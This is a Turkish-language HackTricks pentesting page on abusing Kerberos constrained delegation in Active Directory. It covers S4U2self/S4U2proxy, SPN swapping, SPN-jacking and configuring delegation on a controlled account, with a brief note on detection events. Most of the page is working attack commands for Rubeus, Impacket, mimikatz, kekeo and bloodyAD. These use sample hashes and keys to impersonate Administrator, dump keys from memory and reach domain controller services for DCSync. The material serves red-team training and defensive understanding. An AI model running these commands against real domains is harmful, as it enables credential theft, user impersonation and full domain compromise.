# <span class="translation-source-anchor" id="constrained-delegation"></span>Kısıtlanmış Yetkilendirme

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="constrained-delegation-1"></span>Kısıtlanmış Yetkilendirme

Bunu kullanarak bir Etki Alanı yöneticisi, bir bilgisayarın herhangi bir makinedeki **hizmete** karşı **bir kullanıcıyı veya bilgisayarı taklit etmesine** **izin verebilir** .

- **Kullanıcının kendisi için hizmet (_S4U2self_):** Bir **SPN sahibi hizmet hesabı** genellikle rastgele bir kullanıcı adına kendi hizmetine bir TGS alabilir. Hesapta _userAccountControl_ içinde [TrustedToAuthForDelegation](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) (T2A4D) de varsa, bu TGS **iletilebilir** olur; protokol geçişini **klasik kısıtlı yetkilendirme** için doğrudan kullanışlı kılan da budur.
- **Kullanıcının vekil aracılığıyla hizmet alması (_S4U2proxy_):** Bir **hizmet hesabı** , **msDS-AllowedToDelegateTo** içinde listelenen SPN'lere bir kullanıcı adına TGS alabilir. S4U2Proxy'de kullanılan kanıt bileti, yetkilendirme yapan hizmete yönelik **iletilebilir** bir bilet olmalıdır: ya kurbandan yakalanmış gerçek bir istemci-hizmet bileti ya da **S4U2Self + T2A4D** ile oluşturulmuş bir bilet.

**Not**: AD'de bir kullanıcı ‘_Hesap hassastır ve yetkilendirilemez_’ olarak işaretliyse veya **Protected Users** üyesiyse, kısıtlı yetkilendirme aracılığıyla genellikle bu kullanıcıyı **taklit edemezsiniz** . Modern etki alanlarında, yetkilendirme etkin hesapları hedeflerken yalnızca RC4 varsayımlarına güvenmek yerine **AES** materyalini tercih edin.

Bu, **hizmetin karmasını ele geçirirseniz** , **kullanıcıları taklit edebileceğiniz** ve belirtilen makinelerdeki herhangi bir **hizmete** onların adına **erişim** elde edebileceğiniz anlamına gelir (olası **ayrıcalık yükseltme**).

Üstelik, **yalnızca kullanıcının taklit edebildiği hizmete değil, herhangi bir hizmete de erişiminiz olur** ; çünkü SPN (istenen hizmet adı) denetlenmez (bilette bu kısım şifrelenmez/imzalanmaz). Dolayısıyla, **CIFS hizmetine** erişiminiz varsa, örneğin Rubeus'taki `/altservice` bayrağını kullanarak **HOST hizmetine** de erişebilirsiniz. Aynı SPN değiştirme zayıflığı **Impacket getST -altservice** ve diğer araçlar tarafından da istismar edilir.

Ayrıca, bir **DCSync** saldırısını gerçekleştirmek için gereken şey, **DC üzerindeki LDAP hizmetine erişimdir**.

```bash:Enumerate
# Powerview
Get-DomainUser -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto
Get-DomainComputer -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto

#ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(msds-allowedtodelegateto=*))" --attributes cn,dnshostname,samaccountname,msds-allowedtodelegateto --json
```

```bash:Linux / LDAP enumeration
# NetExec: enumerate constrained / unconstrained / RBCD in one shot
nxc ldap dc.corp.local -u user -p 'Password123!' --find-delegation

# bloodyAD / msldap: LDAP-first enumeration from Linux
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap constrained
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap s4u2proxy
```

**Operatör notu:** **gMSA/sMSA** incelemesinde yalnızca **ADUC** veya BloodHound ekran görüntülerine güvenmeyin. Bu hesaplarda genellikle Delegation sekmesi görünmez; bu nedenle ham **`userAccountControl`** ve **`msDS-AllowedToDelegateTo`** özniteliklerini doğrudan listeleyin.

```bash:Quick Way
# Generate TGT + TGS impersonating a user knowing the hash
Rubeus.exe s4u /user:sqlservice /domain:testlab.local /rc4:2b576acbe6bcfda7294d6bd18041b8fe /impersonateuser:administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:ldap /ptt
```

### <span class="translation-source-anchor" id="protocol-transition-vs-kerberos-only-constrained-delegation"></span>Protokol geçişli ve yalnızca Kerberos kullanan kısıtlı yetkilendirme

Ele geçirilen hesapta **T2A4D** varsa, genellikle yalnızca hizmet anahtarı/TGT ile **`S4U2Self -> S4U2Proxy`** zincirinin tamamını gerçekleştirebilirsiniz.<sup>[[2]](#references)</sup>

Yalnızca **`msDS-AllowedToDelegateTo`** varsa (klasik **"Yalnızca Kerberos kullan"** modu), yetkilendirme yine de istismar edilebilir; ancak S4U2Proxy için kanıt bileti, yetkilendirme yapan hizmete yönelik **iletilebilir bir kullanıcı-hizmet bileti** olmalıdır. Bunun bir yolu, **LSASS/ccache** üzerinden bir kurbanın TGS'sini yakalayıp ikinci aşamaya vermektir (Rubeus'ta `/tgs:`). **İletilemeyen** bir S4U2Self bileti, klasik kısıtlı yetkilendirme için **yeterli değildir** ; elinizdeki tek kanıt bileti buysa, bunun yerine [Kaynak tabanlı kısıtlı yetkilendirmeyi](resource-based-constrained-delegation.md) inceleyin.<sup>[[2]](#references)</sup>

Koşula bağlı başka bir yol da önce yetkilendirme yapan hizmete bir [RBCD](resource-based-constrained-delegation.md) adımı atmaktır: hedef kullanıcı ve hizmet için **iletilebilir** bir bilet üretirse, bu bilet daha sonraki yalnızca Kerberos kullanan S4U2Proxy adımı için kanıt olarak denenebilir. İlk biletin bayraklarını, yetkilendirme yapan hizmetin SPN'sini, hedef izin listesini ve kullanıcıya yönelik yetkilendirme kısıtlamalarını doğrulayın; yalnızca bir RBCD özniteliğini denetlemek, ikinci adımın mümkün olduğunu göstermez.

### <span class="translation-source-anchor" id="cross-domain-constrained-delegation-notes-2025"></span>Etki alanları arası kısıtlı yetkilendirme notları (2025 ve sonrası)

**Windows Server 2012/2012 R2** sürümünden itibaren KDC, S4U2Proxy uzantıları aracılığıyla **etki alanları/ormanlar arasında kısıtlanmış yetkilendirmeyi** destekler. Güncel sürümler (Windows Server 2016–2025) bu davranışı korur ve protokol geçişini belirtmek için iki PAC SID'i ekler:<sup>[[1]](#references)</sup>

- Kullanıcı normal şekilde kimlik doğrulaması yaptığında `S-1-18-1` (**AUTHENTICATION_AUTHORITY_ASSERTED_IDENTITY**).
- Bir hizmet protokol geçişi aracılığıyla kimliği doğruladığında `S-1-18-2` (**SERVICE_ASSERTED_IDENTITY**).

Etki alanları arasında protokol geçişi kullanıldığında PAC içinde `SERVICE_ASSERTED_IDENTITY` bulunmasını bekleyin; bu, S4U2Proxy adımının başarıyla tamamlandığını doğrular.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="impacket--linux-tooling-altservice--full-s4u"></span>Impacket / Linux araçları (altservice ve tam S4U)

Güncel Impacket sürümleri (0.11.x+) Rubeus ile aynı S4U zincirini ve SPN değiştirme özelliğini sunar:<sup>[[2]](#references)</sup>

```bash
# Get TGT for delegating service (hash/aes)
getTGT.py contoso.local/websvc$ -hashes :8c6264140d5ae7d03f7f2a53088a291d

# S4U2self + S4U2proxy in one go, impersonating Administrator to CIFS then swapping to HOST
getST.py -spn CIFS/dc.contoso.local -altservice HOST/dc.contoso.local \
         -impersonate Administrator contoso.local/websvc$ \
         -hashes :8c6264140d5ae7d03f7f2a53088a291d -k -dc-ip 10.10.10.5

# Inject resulting ccache
export KRB5CCNAME=Administrator.ccache
smbclient -k //dc.contoso.local/C$ -c 'dir'

# If you already have a ticket/ccache for the right host, rewrite only the service class offline
# (same SPN-swapping idea as Rubeus /altservice)
tgssub.py -in Administrator.ccache -out Administrator_HOST.ccache -altservice host/dc.contoso.local
export KRB5CCNAME=Administrator_HOST.ccache
```

Önce kullanıcı ST'sini oluşturmayı tercih ediyorsanız (ör. yalnızca çevrimdışı hash varsa), S4U2Proxy için **ticketer.py** ile **getST.py** 'yi birlikte kullanın. Çalışan bir ccache'iniz varsa ve yalnızca aynı ana makine için hizmet sınıfını değiştirmeniz gerekiyorsa `tgssub.py` de kullanışlıdır. Güncel pürüzler için açık Impacket sorunu #1713'e bakın (oluşturulan ST, SPN anahtarıyla eşleşmediğinde KRB_AP_ERR_MODIFIED).<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="spn-jacking-redirecting-a-constrained-delegation-target"></span>SPN ele geçirme: kısıtlanmış yetkilendirme hedefini yönlendirme

Klasik kısıtlanmış yetkilendirme, değişmez bir hedef SID'sini değil, `msDS-AllowedToDelegateTo` içindeki bir **SPN dizesini** yetkilendirir. S4U2Proxy sırasında KDC, o anda bu SPN'nin sahibi olan hesabı bulur ve hizmet biletini bu hesabın uzun süreli anahtarıyla şifreler. Bu nedenle, yetkilendirme yapan hesabın denetiminin yanı sıra başka bir hizmet/bilgisayar hesabı üzerinde `WriteSPN` yetkisi, `SeEnableDelegationPrivilege` olmadan değişmemiş bir yetkilendirme kısıtlamasını başka hedefe yönlendirmeyi sağlar.<sup>[[5]](#references)[[6]](#references)</sup>

İki türü vardır:<sup>[[5]](#references)</sup>

- **Yetim SPN ele geçirme:** Eski sahibi silindiği, yeniden adlandırıldığı veya SPN'si kaldırıldığı için izin verilen SPN sahipsiz kalmıştır. SPN'yi doğrudan istenen hedef hesaba ekleyin.
- **Etkin SPN ele geçirme:** SPN hâlâ bir kaynak hesaba aittir. Yinelenen SPN doğrulaması genellikle hedefe yazmayı engeller; bu nedenle her iki nesnede de `WriteSPN` gerekir: SPN'yi kaynaktan kaldırın, hedefe ekleyin, bileti alın ve özgün kaydı geri yükleyin.

Aşağıdaki soyut Linux akışı, izin verilen bir SPN'yi taşır, güvenliği ihlal edilmiş yetkilendirme sorumlusu olarak S4U'yu çalıştırır ve biletin hizmet adını yeni hedefteki kullanışlı bir hizmetle eşleşecek şekilde yeniden yazar.<sup>[[5]](#references)[[6]](#references)</sup>

```bash
# Omit this deletion for a ghost SPN
bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap delspn "$SOURCE_DN" "$DELEGATED_SPN"

bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap addspn "$TARGET_DN" "$DELEGATED_SPN"

getST.py -dc-ip "$DC_IP" -spn "$DELEGATED_SPN" \
  -impersonate Administrator -altservice "cifs/$TARGET_FQDN" \
  "$DOMAIN/$DELEGATING_ACCOUNT:$DELEGATING_PASSWORD"
```

`-altservice` ikinci ve ayrı bir temel işlemdir. S4U2Proxy bileti artık `$DELEGATED_SPN`'nin sahibi olan hesap için şifrelenmiştir; biletin hizmet adı (`sname`) şifrelenmiş bilet gövdesinin dışında olduğundan, araçlar, hizmeti aynı hesap anahtarını kullanan başka bir hizmet sınıfı/ana makine adıyla değiştirebilir. SPN ele geçirme önce bileti koruyan **hesap anahtarını** değiştirirken, hizmet sınıfını değiştirme işlemi **biletin sunulacağı yeri** değiştirir.<sup>[[5]](#references)[[6]](#references)</sup>

Etkin ele geçirme durumunda, meşru hizmetin kesintiye uğramasını önlemek için bilet alındıktan hemen sonra iki LDAP yazma işlemini tersine çevirin. Bilgisayar hesabı denetiminin etkin olduğu DC'lerde, bir bilgisayardan `servicePrincipalName` kaldırılıp kısa süre sonra başka bir bilgisayara eklendiği **4742** Güvenlik olaylarını araştırın; özellikle SPN ana makine adı hedefin `dNSHostName` değerinden farklıysa. **4769** olayıyla ilişkilendirin: S4U2Self'te istemci ve hizmet olarak aynı hesap sunulurken, S4U2Proxy **Transited Services** alanını doldurur.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="configuring-delegation-on-a-controlled-account"></span>Denetiminizdeki bir hesapta yetkilendirmeyi yapılandırma

Bu yöntem, bilgisayar veya hizmet hesabının yetkilendirme özniteliklerine **etkin yazma erişimi** (örneğin `GenericAll` ya da ardından ACL değişikliği yapılan `WriteDACL`) **ve** LDAP değişikliğini yapan hesap için `SeEnableDelegationPrivilege` kullanıcı hakkı gerektirir. Microsoft, `msDS-AllowedToDelegateTo` değiştirildiğinde bu ayrıcalığı zorunlu kılar; yalnızca nesne denetimi hakları bunu aşmaya yetmez. Protokol geçişi delegasyonunu ayarlamak için **bloodyAD** gibi bir LDAP istemcisi kullanmadan önce her iki ön koşulu da kontrol edin yetkilendirmesini.<sup>[[Microsoft ADTS modify-operation security checks](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c714e48c-ea21-48b0-913d-fc065ab3dda3)]</sup>

```bash
# Set TRUSTED_TO_AUTH_FOR_DELEGATION and point delegation to CIFS/DC
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local add uac WEBSRV$ -f TRUSTED_TO_AUTH_FOR_DELEGATION
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local set object WEBSRV$ msDS-AllowedToDelegateTo -v 'cifs/dc.corp.local'
```

Mevcut bir bilgisayar hesabı, `ms-DS-MachineAccountQuota` sıfır olsa bile aday olabilir; bu kota, varsayılan yeni bilgisayar oluşturma yolunu sınırlar, mevcut bir nesne üzerindeki hakları değil. Yapılandırılmış yetkilendirmeyi kullanmak için ayrıca yetki devreden hesabın anahtarını veya parolasını denetlemeniz, geçerli bir hizmet asıl adına ve kimlik bilgileri devredilebilir bir hedef kullanıcıya sahip olmanız gerekir. Bu koşullar ve dizindeki etkin erişim ayrı ayrı denetlenmelidir.

- Adım 1: **İzin verilen hizmetin TGT'sini alın**

```bash:Get TGT
# The first step is to get a TGT of the service that can impersonate others
## If you are SYSTEM in the server, you might take it from memory
.\Rubeus.exe triage
.\Rubeus.exe dump /luid:0x3e4 /service:krbtgt /nowrap

# If you are SYSTEM, you might get the AES key or the RC4 hash from memory and request one
## Get AES/RC4 with mimikatz
mimikatz sekurlsa::ekeys

## Request with aes
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05 /opsec /nowrap

# Request with RC4
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /rc4:8c6264140d5ae7d03f7f2a53088a291d
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /rc4:cc098f204c5887eaa8253e7c2749156f /outfile:TGT_websvc.kirbi
```

> [!WARNING]
> Bilgisayarda SYSTEM olmadan TGT bileti veya **RC4** ya da **AES256** elde etmenin **başka yolları da vardır** ; bunlara Printer Bug, kısıtlanmamış yetkilendirme, NTLM aktarma ve Active Directory Sertifika Hizmeti'nin kötüye kullanılması dahildir.
>
> **Yalnızca bu TGT biletine (veya özetine) sahip olmak, bilgisayarın tamamını ele geçirmeden bu saldırıyı gerçekleştirmenizi sağlar.**

- Adım 2: **Kullanıcıyı taklit ederek hizmet için TGS alın**

```bash:Using Rubeus
# Obtain a TGS of the Administrator user to self
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /impersonateuser:Administrator /outfile:TGS_administrator

# Obtain service TGS impersonating Administrator (CIFS)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /outfile:TGS_administrator_CIFS

#Impersonate Administrator on different service (HOST)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:HOST /outfile:TGS_administrator_HOST

# Get S4U TGS + Service impersonated ticket in 1 cmd (instead of 2)
.\Rubeus.exe s4u /impersonateuser:Administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /user:dcorp-adminsrv$ /ticket:TGT_websvc.kirbi /nowrap

#Load ticket in memory
.\Rubeus.exe ptt /ticket:TGS_administrator_CIFS_HOST-dcorp-mssql.dollarcorp.moneycorp.local
```

```bash:kekeo + Mimikatz
#Obtain a TGT for the constrained-delegation user
tgt::ask /user:dcorp-adminsrv$ /domain:dollarcorp.moneycorp.local /rc4:8c6264140d5ae7d03f7f2a53088a291d

#Get a TGS for the service you are allowed (in this case time) and for other one (in this case LDAP)
tgs::s4u /tgt:TGT_dcorpadminsrv$@DOLLARCORP.MONEYCORP.LOCAL_krbtgt~dollarcorp.moneycorp.local@DOLLAR CORP.MONEYCORP.LOCAL.kirbi /user:Administrator@dollarcorp.moneycorp.local /service:time/dcorp-dc.dollarcorp.moneycorp.LOCAL|ldap/dcorpdc.dollarcorp.moneycorp.LOCAL

#Load the TGS in memory
Invoke-Mimikatz -Command '"kerberos::ptt TGS_Administrator@dollarcorp.moneycorp.local@DOLLARCORP.MONEYCORP.LOCAL_ldap~ dcorp-dc.dollarcorp.moneycorp.LOCAL@DOLLARCORP.MONEYCORP.LOCAL_ALT.kirbi"'
```

[**ired.team'de daha fazla bilgi.**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation) ve [**https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61**](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Kerberos Kısıtlı Yetkilendirmeye Genel Bakış (Microsoft Learn, 2025)](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [2] [Impacket ile Yetkilendirmenin Kötüye Kullanılması (Bölüm 2): Kısıtlı Yetkilendirme (Black Hills, 2025)](https://www.blackhillsinfosec.com/abusing-delegation-with-impacket-part-2/)
- [3] [Kerberos Kısıtlı Yetkilendirme (ired.team)](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation)
- [4] [Kerberosity Alan Adını Öldürdü: Kerberos'a Saldırgan Bakış (SpecterOps)](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [5] [Elad Shamir - SPN-jacking: WriteSPN Kötüye Kullanımında Uç Bir Durum](https://www.semperis.com/blog/spn-jacking-an-edge-case-in-writespn-abuse/)
- [6] [0xdf - HTB Korsanı](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)

{{#include ../../banners/hacktricks-training.md}}
